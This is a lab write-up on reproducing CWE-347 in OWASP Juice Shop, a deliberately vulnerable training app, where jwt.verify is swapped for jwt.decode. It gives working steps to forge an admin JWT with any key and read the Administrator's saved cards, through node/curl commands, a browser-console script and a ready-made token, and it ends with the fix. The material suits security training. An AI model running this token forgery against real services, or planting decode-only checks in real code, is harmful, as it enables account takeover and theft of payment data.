# CWE-347 — Reproduction Steps (OWASP Juice Shop)
**Vulnerability:** Improper Verification of Cryptographic Signature (CWE-347)
**Related CWEs:** CWE-287 (Improper Authentication), CWE-345 (Insufficient Verification of Data Authenticity)
**OWASP Top 10:** A07:2021 — Identification and Authentication Failures
**Location:** `lib/insecurity.ts` → function `updateAuthenticatedUsers` (~line 189)
**Compiled location:** `build/lib/insecurity.js` → line 211
**Root cause:** the session middleware populates the shared identity map using `jwt.decode(token)`
instead of `jwt.verify(token, publicKey, …)`. The token's cryptographic signature is never checked,
so a forged token signed with any key is trusted and stored as a real user identity.

---

## Prerequisites

- OWASP Juice Shop set up locally (repo root, e.g. `.../juice-shop_CWE_347`).
- Node.js v22+ installed.
- The vulnerable code applied in `lib/insecurity.ts` (see "The vulnerable code" at the bottom).

---

## Part 1 — Introduce the vulnerability

### Step 1 — Open the file
```bash
cd /Users/apple/Documents/deepika/Juiceshop/juice-shop_CWE_347
nano lib/insecurity.ts
```

### Step 2 — Find the `updateAuthenticatedUsers` function (~line 189)

**Find this (safe original):**
```ts
jwt.verify(token, publicKey, (err: Error | null, decoded: any) => {
  if (err === null && decoded?.data !== undefined) {
    authenticatedUsers.put(token, decoded)
    res.cookie('token', token)
  }
})
```

**Replace it with this (vulnerable version):**
```ts
const decoded: any = jwt.decode(token)
if (decoded?.data !== undefined) {
  authenticatedUsers.put(token, decoded)
  res.cookie('token', token)
}
```

### Step 3 — Save and confirm the change is in the source
```bash
grep -n "jwt.decode(token)" lib/insecurity.ts
```
Expected output:
```
189:    const decoded: any = jwt.decode(token)
```
Vulnerability is in the source. ✅

---

## Part 2 — Build and run

### Step 4 — Build the app
```bash
npm run build
```

### Step 5 — Confirm the vulnerable code compiled
```bash
grep -n "decode(token)" build/lib/insecurity.js
```
Expected output:
```
76:  const decode = (token) => { return jws_1.default.decode(token)?.payload; };
211:        const decoded = jsonwebtoken_1.default.decode(token);
```
Line 211 confirms decode() is in the compiled build. ✅

### Step 6 — Start the app (leave this terminal running)
```bash
npm start
```
Wait for: `Server listening on port 3000`.
> If port 3000 is busy: `lsof -ti:3000 | xargs kill -9` then `npm start` again.

### Step 7 — Confirm the server is up
```bash
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:3000/
```
Expected: `200` ✅

---

## Part 3 — Forge a token and prove the flaw

### Step 8 — Open a new terminal at the repo root
```bash
cd /Users/apple/Documents/deepika/Juiceshop/juice-shop_CWE_347
```

### Step 9 — Generate a forged token (signed with a FAKE key — no password needed)
```bash
node -e "const jwt=require('jsonwebtoken'); console.log(jwt.sign({data:{id:1,email:'admin@juice-sh.op',role:'admin'}}, 'attacker-fake-key', {algorithm:'HS256'}))"
```
This prints a long token string. It is forged because it is signed with `attacker-fake-key`, not the server's real private key.

### Step 10 — Prove verify() rejects it but decode() accepts it (the core proof)
```bash
node -e "const jwt=require('jsonwebtoken'); const f=jwt.sign({data:{id:1,email:'admin@juice-sh.op',role:'admin'}},'attacker-fake-key',{algorithm:'HS256'}); console.log('verify() result:'); try{ jwt.verify(f, require('fs').readFileSync('encryptionkeys/jwt.pub')); console.log('  accepted (unexpected)'); }catch(e){ console.log('  REJECTED ->', e.message); } console.log('decode() (insecurity.js:211) result:'); console.log('  ACCEPTED ->', JSON.stringify(jwt.decode(f).data));"
```

Expected output:
```
verify() result:
  REJECTED -> <signature error>
decode() (insecurity.js:211) result:
  ACCEPTED -> {"id":1,"email":"admin@juice-sh.op","role":"admin"}
```

This is the proof:
- `verify()` rejects the forged token (signature is invalid). ✅
- `decode()` — the exact call your vulnerable code runs at line 211 — accepts it and returns the attacker's chosen identity. ❌

**CWE-347 confirmed.** ✅

---

## Part 4 — Runtime confirmation

### Step 11 — Send the forged token to the server
```bash
TOKEN=$(node -e "const jwt=require('jsonwebtoken'); console.log(jwt.sign({data:{id:1,email:'admin@juice-sh.op',role:'admin'}}, 'attacker-fake-key', {algorithm:'HS256'}))")
curl -s http://localhost:3000/api/Cards -H "Authorization: Bearer $TOKEN"
```

Expected — the forged `id:1` token returns the **Administrator's saved credit cards**:
```
{"status":"success","data":[{"UserId":1,"id":3,"fullName":"Administrator","cardNum":"************4368",...},{"UserId":1,...}]}
```

> **Why the `Authorization` header and not a cookie?** `appendUserId` (insecurity.ts:178) looks up
> the poisoned identity map with `tokenMap[utils.jwtFrom(req)]`, and `jwtFrom` (utils.ts:163) reads
> the token **only** from the `Authorization: Bearer` header — it ignores the cookie. Sending the
> token **only** as a cookie (`-b "token=$TOKEN"`) makes `jwtFrom` return `undefined`, so the
> lookup is `tokenMap[undefined]` → the handler throws
> `"Cannot read properties of undefined (reading 'data')"`. Use the `Authorization` header (which
> is also what the browser sends). The server-side `updateAuthenticatedUsers` accepts either a
> cookie or the header, but `appendUserId` needs the header.

> Note: Some routes also carry a second express-jwt guard (`isAuthorized()`) that independently
> checks the signature, so they may still return 401. This does NOT disprove the flaw — it only
> means that specific route has an extra layer. `/api/Cards` is registered with `appendUserId()`
> but **no** `isAuthorized()` (`server.ts:471`), which is why it is exploitable.

### Step 12 — The stack trace proof (bonus)
Sending a completely invalid token produces a stack trace confirming the vulnerable call path:
```bash
curl -s http://localhost:3000/api/Cards -b "token=totally.fake.garbage"
```
The error response shows:
```
at module.exports.decode (.../node_modules/jsonwebtoken/index.js:4:25)
at .../build/lib/insecurity.js:211:48
```
This confirms the request reached `jsonwebtoken.decode()` at line 211 with no prior signature check. ✅

---

## Part 5 — Reproduce in the UI (browser console)

This proves the exact same flaw from the browser, with **no login and no password**. It was
tested against the running server and returns the Administrator's saved credit cards.

> **Why this route?** `/api/Cards` is registered in `server.ts:471` as
> `app.get('/api/Cards', security.appendUserId(), ...)` — it has `appendUserId()` but **no
> `isAuthorized()` guard**. `appendUserId` (insecurity.ts:178) blindly trusts the
> `authenticatedUsers` map that the vulnerable `jwt.decode` (insecurity.ts:189) poisons. So a
> forged token = read any user's data. Routes that *do* carry `isAuthorized()`, and `whoami`
> (which calls `verify()`), will still reject the forged token — that is the second layer, not a
> disproof.

### Prerequisites
- Vulnerable build running (Parts 1–2 done), server up on `http://localhost:3000`.
- Browser logged **out**, with clean storage. **Do not log in at any point.**

### Step UI-1 — Open the app and DevTools
Go to `http://localhost:3000`, press `F12` → **Console** tab.

### Step UI-2 — Baseline: confirm you have no access yet
Paste in the console:
```js
fetch('/api/Cards').then(r => console.log("No token → HTTP", r.status));
```
Expected: `No token → HTTP 401`. No identity = no access. ✅

### Step UI-3 — Forge AND inject the token (entirely in the console, no terminal)
HS256 is just an HMAC, so the console can forge the token itself. Paste the whole block and wait
for the red "Forged token injected" line:
```js
(async () => {
  const b64url = buf => btoa(String.fromCharCode(...new Uint8Array(buf)))
    .replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
  const enc = s => new TextEncoder().encode(s);
  const header  = { alg:"HS256", typ:"JWT" };
  const payload = { data:{ id:1, email:"admin@juice-sh.op", role:"admin" },
                    iat: Math.floor(Date.now()/1000) };
  const h = b64url(enc(JSON.stringify(header)));
  const p = b64url(enc(JSON.stringify(payload)));
  const key = await crypto.subtle.importKey("raw", enc("attacker-fake-key"),
    { name:"HMAC", hash:"SHA-256" }, false, ["sign"]);
  const sig = b64url(await crypto.subtle.sign("HMAC", key, enc(`${h}.${p}`)));
  const token = `${h}.${p}.${sig}`;
  localStorage.setItem("token", token);
  document.cookie = "token=" + token + "; path=/";
  console.log("%cForged token injected (signed with attacker-fake-key):","color:#c0392b;font-weight:bold", token);
})();
```
> The frontend sends `Authorization: Bearer <localStorage.token>`; the cookie makes the server's
> `updateAuthenticatedUsers` (which reads `req.cookies.token || jwtFrom(req)`) key the map the
> same way. Setting both is what makes the UI exploit reliable.

### Step UI-4 — Verify it is a REAL 3-part JWT (never a placeholder)
```js
localStorage.getItem("token").split(".").length   // must print 3
```
> ⚠️ If this prints `1`, you stored junk (e.g. a literal string like `NEWTOKEN`). An invalid
> token makes every request throw `UnauthorizedError` and Angular's auth guard loops → the app
> gets stuck in **endless reload** and nothing is clickable. Clear storage (see Step UI-7) and
> redo Step UI-3. Only ever store the real token produced by the block above.

### Step UI-5 — Proof #1: read the admin's cards from the console
```js
fetch('/api/Cards', { headers: { Authorization: 'Bearer ' + localStorage.token } })
  .then(r => r.json()).then(d => console.table(d.data));
```
Expected — the **Administrator's saved credit cards** (unavailable in Step UI-2):
```
UserId: 1, fullName: "Administrator", cardNum: "************4368", ...
UserId: 1, fullName: "Administrator", cardNum: "************8108", ...
```
**CWE-347 confirmed in the browser.** A token `verify()` rejects was accepted by `decode()`,
poisoning the identity map, and you read user 1's payment data with no login. ✅

### Step UI-6 — Proof #2: see it on the actual page
1. Reload (`F5`). The navbar now shows you as logged in — no password was entered.
2. Open `http://localhost:3000/#/saved-payment-methods`
   (or: account icon → **Orders & Payment → My Payment Options**).
3. The page displays the **Administrator's stored cards** (ending `4368` and `8108`).

### Step UI-7 — Reset / un-stick the browser
If the app is looping or when you are done, clear the forged state:
```js
localStorage.clear(); sessionStorage.clear();
document.cookie = "token=; path=/; expires=Thu, 01 Jan 1970 00:00:00 GMT";
location.reload();
```
> If the page reloads too fast to type: DevTools → **Application** tab → **Clear site data**
> (Firefox: **Storage** → right-click the `localhost:3000` origin → *Delete All*), then reload.
> Or in **Sources**, press `F8` to pause JS, run the snippet, then reload.

### Terminal equivalent of the UI proof (same flaw, via curl)
```bash
cd /Users/apple/Documents/deepika/Juiceshop/juice-shop_CWE_347
TOKEN=$(node -e "const jwt=require('jsonwebtoken'); console.log(jwt.sign({data:{id:1,email:'admin@juice-sh.op',role:'admin'}}, 'attacker-fake-key', {algorithm:'HS256'}))")

# Baseline: no token is rejected
curl -s -o /dev/null -w "no token  -> HTTP %{http_code}\n" http://localhost:3000/api/Cards

# Forged token returns the Administrator's cards
curl -s "http://localhost:3000/api/Cards" -b "token=$TOKEN" -H "Authorization: Bearer $TOKEN"
```
Expected:
```
no token  -> HTTP 401
{"status":"success","data":[{"UserId":1,"fullName":"Administrator","cardNum":"************4368",...}, ...]}
```

---

## Part 6 — Point-and-click UI method (jwt.io + DevTools, no console typing)

Use this when you want to avoid the Console entirely: generate the token on a website, then plant it
with Chrome DevTools' Storage panel. (A tested example token is provided so you can skip generation.)

### 6.1 Generate the forged token on jwt.io
1. Open **https://jwt.io** (the "JWT Debugger").
2. Click the **JWT Encoder** tab (top-center toggle). ⚠️ The default **JWT Decoder** tab is
   read-only — it only decodes a pasted token; you cannot create one there.
3. **Header** box:
   ```json
   {"alg":"HS256","typ":"JWT"}
   ```
4. **Payload / Data** box:
   ```json
   {"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"}}
   ```
5. **Secret / "Sign JWT"** box: type any value, e.g. `attacker-fake-key`.
   > The secret value is **irrelevant** — the server never verifies the signature (that is the
   > CWE-347 flaw). Even jwt.io's default secret produces a token that works.
6. Copy the token from the **Encoded JWT** box on the right (use the **copy icon** — the token is
   one continuous string even though it wraps across lines).

**Ready-made example token** (payload `{id:1, email:"admin@juice-sh.op", role:"admin"}`) — paste this
directly and skip generation:
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJkYXRhIjp7ImlkIjoxLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIn19.94IJ4aWiWm9D-4O1WdRByo2tCne2zG9BbcL03EK6DvI
```

### 6.2 Plant the token with DevTools (Application → Storage)
Open `http://localhost:3000`, press `F12`, open the **Application** tab. The token must be stored in
**two** places, and the name must be **exactly `token`** (lowercase).

**A) Local Storage** — the frontend reads this and sends it as the `Authorization: Bearer` header:
1. Left sidebar → **Local storage** → `http://localhost:3000`.
2. **Double-click** the empty area under the **Key** column to open an editable row.
3. Key = **`token`**  ← ⚠️ type `token`, NOT `Key` (that word is only the column header).
4. Press **Tab** → paste the JWT into **Value** → **Enter**.

**B) Cookies** — the server's `updateAuthenticatedUsers` reads `req.cookies.token`:
5. Left sidebar → **Cookies** → `http://localhost:3000`.
6. **Double-click** under the **Name** column → Name = **`token`** → **Tab** → paste the JWT into
   **Value** → set **Path** = `/` → **Enter**.

### 6.3 Reload and view the result
7. Press `F5`.
8. **Account** icon → **Orders & Payment → My Payment Options**
   (or go to `http://localhost:3000/#/saved-payment-methods`).
9. The page shows the **Administrator's saved cards** (ending `4368` and `8108`) — accessed with a
   self-made token, no login. ✅ **CWE-347 reproduced in the UI.**

### 6.4 Common mistakes (all look like "nothing happens")
| Symptom | Cause | Fix |
|---|---|---|
| Empty Payment Options page | Entry named **`Key`** instead of `token` | Double-click the name cell, rename to `token` |
| Can't create a token | Still on jwt.io **Decoder** tab (read-only) | Switch to the **Encoder** tab |
| Every request 401 / **endless reload** | Stored a non-JWT value (e.g. `NEWTOKEN`) | Value must be a real 3-part JWT (two dots). Clear it and re-paste |
| Cards still don't load | Only the cookie was set | `localStorage.token` must also be set (frontend sends the Bearer header from it) |

### 6.5 One-paste Console fallback (if the Storage grid won't let you type)
Click the **Console** tab and paste (uses the example token — replace with your own if needed):
```js
const t = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJkYXRhIjp7ImlkIjoxLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIn19.94IJ4aWiWm9D-4O1WdRByo2tCne2zG9BbcL03EK6DvI";
localStorage.setItem("token", t);
document.cookie = "token=" + t + "; path=/";
location.reload();
```
If you already stored it under the wrong name `Key`, fix it with:
```js
const t = localStorage.getItem("Key");
localStorage.setItem("token", t); localStorage.removeItem("Key");
document.cookie = "token=" + t + "; path=/";
location.reload();
```

### 6.6 Reset
DevTools → **Application** → **Clear site data** (or delete the `token` localStorage row + cookie),
then reload.

---

## Summary of proof

| Check | Command | Expected result | Status |
|---|---|---|---|
| Vulnerable code in source | `grep -n "jwt.decode(token)" lib/insecurity.ts` | line 189 | ✅ |
| Compiled into build | `grep -n "decode(token)" build/lib/insecurity.js` | line 211 | ✅ |
| Server is running | `curl -w "%{http_code}" http://localhost:3000/` | 200 | ✅ |
| verify() rejects forged token | Step 10 | REJECTED | ✅ |
| decode() accepts forged token | Step 10 | ACCEPTED -> {id:1, admin@juice-sh.op} | ✅ CWE-347 |
| UI/browser: no token blocked | Step UI-2 | `/api/Cards` -> 401 | ✅ |
| UI/browser: forged token reads admin cards | Step UI-5 / UI-6 | Administrator's cards (****4368, ****8108) | ✅ CWE-347 |

---

## What this can exploit (impact)

- **Authentication bypass** — act as any user with a self-made token; no password or login needed.
- **Identity spoofing** — forge any id / email and the server treats you as that person.
- **Account takeover (horizontal)** — operate as any customer: access their saved cards, addresses, basket, orders, and wallet.
- **Privilege escalation (vertical)** — forge role:"admin" or role:"accounting" to reach privileged functions.
- **Sensitive data exposure** — read any user's PII and payment details under a forged identity.
- **Data integrity loss** — modify orders, change profile data, or delete records as the victim.
- **Full session-trust collapse** — one forged token undermines every feature that asks "who is this user?"

---

## Blast radius (why one change affects the whole app)

`updateAuthenticatedUsers` is global middleware — it runs on every request. Its output feeds:

| Component | File | How affected |
|---|---|---|
| `authenticatedUsers` map | `lib/insecurity.ts` | poisoned with forged identity |
| `appendUserId()` | `lib/insecurity.ts:185` | stamps forged UserId onto every request |
| `authenticatedUsers.from()` | `lib/insecurity.ts` | returns forged identity to 26 consumers |
| `payment.ts` | `routes/payment.ts` | serves victim's cards (where UserId=forged) |
| `address.ts` | `routes/address.ts` | serves victim's addresses |
| `order.ts` | `routes/order.ts` | victim's wallet reachable |
| `saveLoginIp.ts` | `routes/saveLoginIp.ts` | writes under forged identity |
| Frontend | account menu, profile | displays forged identity |

**NOT reachable via this flaw (precision check):**
- `isAuthorized()` routes — carry a separate express-jwt signature check (27 registrations).
- `isAccounting()` / `isDeluxe()` role gates — use a separate `verify()` call.

---

## Reset / Fix

Restore signature verification in `lib/insecurity.ts` then `npm run build`.

**Vulnerable code (CWE-347):**
```ts
const decoded: any = jwt.decode(token)      // NO signature check
if (decoded?.data !== undefined) {
  authenticatedUsers.put(token, decoded)    // forged identity trusted
  res.cookie('token', token)
}
```

**Fixed code (secure):**
```ts
jwt.verify(token, publicKey, (err: Error | null, decoded: any) => {
  if (err === null && decoded?.data !== undefined) {
    authenticatedUsers.put(token, decoded)  // only trusted after signature check
    res.cookie('token', token)
  }
})
```

**One-line summary for a report:**
> CWE-347 confirmed. lib/insecurity.ts updateAuthenticatedUsers (compiled build/lib/insecurity.js:211)
> uses jwt.decode(token) instead of jwt.verify(token, publicKey). A token signed with an attacker key
> is rejected by verify() but accepted by decode(), yielding forged identity
> {id:1, email:"admin@juice-sh.op", role:"admin"} with no password or login required.
